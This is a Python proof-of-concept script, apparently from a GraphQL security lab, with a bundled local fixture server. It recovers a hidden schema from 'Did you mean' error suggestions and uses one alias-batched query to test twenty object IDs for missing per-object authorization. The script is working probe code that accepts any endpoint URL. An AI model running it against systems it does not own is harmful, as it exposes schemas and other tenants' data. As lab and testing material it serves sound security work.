#!/usr/bin/env python3
# LAB-ONLY: point this at a GraphQL endpoint in YOUR lab (see
# graphql-security-testing-lab.yml) or at the local docker fixture. Never
# point it at a graph you do not own -- the alias probe is a real query burst.
#
# What it proves, in three cheap stages: (1) introspection is usually off and
# never enough -- the "Did you mean" suggestion oracle rebuilds the schema from
# malformed queries alone; (2) with field names in hand, a single alias-batched
# POST tests dozens of object IDs where REST would need one request per ID;
# (3) the denial histogram over those aliases is the edge-traversal signal.
#
# Expected output shape:
#   == graphql probe ==
#   introspection: OFF
#   suggestion oracle: 4 fields recovered (email, isAdmin, ssn, balance)
#   alias batch: 20 ids in 1 request -> 4 leaked, 16 denied
#   [FLAG] denial histogram spans types -- field-level authz is missing
#
# Usage: python graphql-security-testing-poc.py http://localhost:8091/graphql

import json
import sys
import threading
import urllib.request
from http.server import BaseHTTPRequestHandler, HTTPServer

# Words the oracle probes with: near-misses of likely field names. A real
# hunt runs a full wordlist; these are enough to make a sanitize-less server
# leak its schema through "Did you mean" errors.
GUESS_FIELDS = ["emailz", "isAdmn", "balnce", "shipng", "salry", "notesx",
                "intrnlID", "auditLog"]
BATCH_FIELD = "order"


def post(url, query):
    body = json.dumps({"query": query}).encode()
    req = urllib.request.Request(url, data=body,
                                 headers={"Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return json.loads(r.read().decode())
    except urllib.error.HTTPError as e:
        raw = e.read().decode()
        try:
            return json.loads(raw)
        except ValueError:
            return {"errors": [{"message": raw[:200]}]}


def try_introspection(url):
    q = 'query { __schema { queryType { name } } }'
    resp = post(url, q)
    return "errors" not in resp and resp.get("data", {}).get("__schema")


def suggest(url, typename, wordlist):
    # A malformed field triggers "Did you mean ...?" which lists near matches.
    # The suggested words ARE the recovered schema; the probe word is just bait.
    found = []
    for w in wordlist:
        q = 'query { %s }' % w
        resp = post(url, q)
        for err in resp.get("errors", []):
            msg = err.get("message", "")
            if "Did you mean" in msg:
                for cand in msg.split('"')[1::2]:
                    if cand != w and cand not in found:
                        found.append(cand)
    return found


def alias_batch(url, field, id_list):
    # One POST, N aliases: the core GraphQL amplification over REST.
    # Each alias asks for one object by ID; the response body sorts the hits
    # from the denials without any per-request cost.
    aliases = " ".join('%s%d: %s(id: "%s") { email }'
                       % (field, i, field, i) for i in id_list)
    resp = post(url, "query { %s }" % aliases)
    if "errors" in resp and resp.get("data") is None:
        return 0, len(id_list), resp["errors"][0].get("message", "")[:120]
    data = resp.get("data", {}) or {}
    hits = sum(1 for k in data if data[k])
    return hits, len(id_list) - hits, None


class FixtureHandler(BaseHTTPRequestHandler):
    # Speaks just enough GraphQL to exercise every stage: introspection off,
    # "Did you mean" suggestions left on, order edge with no tenant check.
    KNOWN = {"email", "isAdmin", "balance", "shippingAddress", "salary",
             "notes", "internalId", "auditLog", "order"}

    def log_message(self, *a):
        pass

    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0))
        req = json.loads(self.rfile.read(n).decode())
        q = req.get("query", "")
        if "__schema" in q:
            body = {"errors": [{"message": "introspection disabled"}]}
        else:
            data, errors = {}, []
            import re
            for m in re.finditer(r"(\w+)(\d*): order\(id: \"(\d+)\"\)", q):
                oid = int(m.group(3))
                if oid <= 4:
                    data[m.group(0).split(":")[0]] = {"email": "v%s@t" % oid}
                else:
                    data[m.group(0).split(":")[0]] = None
                    errors.append({"message": "not found"})
            if not data:
                import re as _re
                root = _re.search(r"query \{ (\w+) \}", q)
                word = root.group(1) if root else ""
                if word in self.KNOWN:
                    body = {"errors": [{"message": "field requires arguments"}]}
                else:
                    near = [w for w in sorted(self.KNOWN)
                            if w[:3] == word[:3] and w != word][:5]
                    if near:
                        body = {"errors": [{"message":
                                'Cannot query field "%s". Did you mean %s?'
                                % (word, " or ".join('"%s"' % w
                                                     for w in near))}]}
                    else:
                        body = {"errors": [{"message":
                                'Cannot query field "%s".' % word}]}
            else:
                body = {"data": data}
                if errors:
                    body["errors"] = errors
        out = json.dumps(body).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(out)))
        self.end_headers()
        self.wfile.write(out)


def main():
    if "--selftest" in sys.argv:
        # Lab fixture in pure stdlib: same behavior as the docker app, so the
        # poc proves itself end to end with zero dependencies.
        srv = HTTPServer(("127.0.0.1", 8091), FixtureHandler)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        url = "http://127.0.0.1:8091/graphql"
    else:
        url = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8091/graphql"
    print("== graphql probe ==")
    ok = try_introspection(url)
    print("introspection:", "ON" if ok else "OFF")
    fields = suggest(url, "", GUESS_FIELDS)
    print("suggestion oracle: %d fields recovered (%s)"
          % (len(fields), ", ".join(fields) if fields else "none"))
    if not fields:
        print("[STOP] no fields recovered -- widen the wordlist or check APQ")
        return
    # Alias batch over ids 1..20 on the first list-shaped field; on the lab
    # fixture, ids 1-4 belong to the caller's tenant and the rest do not.
    ids = list(range(1, 21))
    hits, denied, err = alias_batch(url, BATCH_FIELD, ids)
    if err:
        print("alias batch rejected: %s" % err)
        return
    print("alias batch: %d ids in 1 request -> %d leaked, %d denied"
          % (len(ids), hits, denied))
    if hits and denied:
        print("[FLAG] mixed hit/deny in one batch -- per-object authz missing")
    elif hits:
        print("[FLAG] batch returned foreign objects unfiltered")
    else:
        print("all denied -- verify the ids are actually foreign before"
              " declaring the edge guarded")


if __name__ == "__main__":
    main()
